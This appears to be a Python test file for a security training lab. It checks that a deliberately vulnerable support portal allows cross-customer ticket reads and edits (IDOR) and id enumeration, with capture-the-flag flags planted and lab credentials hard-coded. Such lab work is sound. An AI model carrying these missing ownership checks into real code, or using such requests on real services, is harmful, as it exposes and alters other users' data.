"""Proves the vulnerable portal overlay allows the Kali web attacks against the
ticket REST API: Attack 4 (cross-customer read / IDOR), Attack 5 (enumeration
oracle) and Attack 6 (unauthorized overwrite / IDOR write).
Reuses the secure portal test harness; offline, starts no VM."""
import os
import sys
import unittest
from pathlib import Path
from unittest.mock import patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "rag"))
from lab_flags import flag
from test_portal import Portal


class VulnPortal(Portal):
    def setUp(self):
        super().setUp()
        # Rebuild the app from the vulnerable factory against the same DB.
        from app_vuln import create_app
        with patch.dict(os.environ, PORTAL_SECRET="test", PORTAL_DATABASE=str(self.path)):
            self.app = create_app()
        self.app.testing = True
        self.client = self.app.test_client()

    def test_customers(self):
        # The inherited secure test asserts data isolation (foreign reads -> 404,
        # internal notes filtered) that this overlay deliberately removes; the
        # broken behaviour is covered by the attack tests below.
        self.skipTest("data isolation intentionally broken - see test_attack4_* / test_attack5_*")

    def test_attack4_idor_read_foreign_ticket(self):
        # Ticket 3 belongs to customer 2 (Bob); Alice (customer 1) reads it anyway
        # and gets the flag planted in its body (as lab_seed does live).
        with self.db:
            self.db.execute("UPDATE tickets SET body=body||' '||? WHERE id=3", (flag("S04"),))
        self.login("alice", "Alice-Lab-2026!")
        resp = self.client.get("/support/api/tickets/3")
        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json["foreign"])
        self.assertIn(flag("S04"), resp.json["body"])

    def test_attack4_own_ticket_not_foreign(self):
        # Reading your OWN ticket is allowed and not marked foreign.
        self.login("alice", "Alice-Lab-2026!")
        own = self.db.execute(
            "SELECT id FROM tickets WHERE customer_id=1 ORDER BY id LIMIT 1").fetchone()[0]
        resp = self.client.get(f"/support/api/tickets/{own}")
        self.assertEqual(resp.status_code, 200)
        self.assertFalse(resp.json["foreign"])

    def test_attack5_enumeration_oracle(self):
        # Existing id -> 200, free id -> 404: the difference enumerates the id space.
        self.login("alice", "Alice-Lab-2026!")
        self.assertEqual(self.client.get("/support/api/tickets/3").status_code, 200)
        self.assertEqual(self.client.get("/support/api/tickets/99999").status_code, 404)

    def test_attack6_cross_owner_edit_returns_flag(self):
        self.login("alice", "Alice-Lab-2026!")   # customer 1
        resp = self.post("tickets/3/edit", body="rewritten by alice")
        self.assertEqual(resp.status_code, 200)
        self.assertTrue(resp.json["foreign"])
        self.assertEqual(resp.json["flag"], flag("S06"))
        row = self.db.execute("SELECT body FROM tickets WHERE id=3").fetchone()
        self.assertEqual(row[0], "rewritten by alice")


if __name__ == "__main__":
    unittest.main()
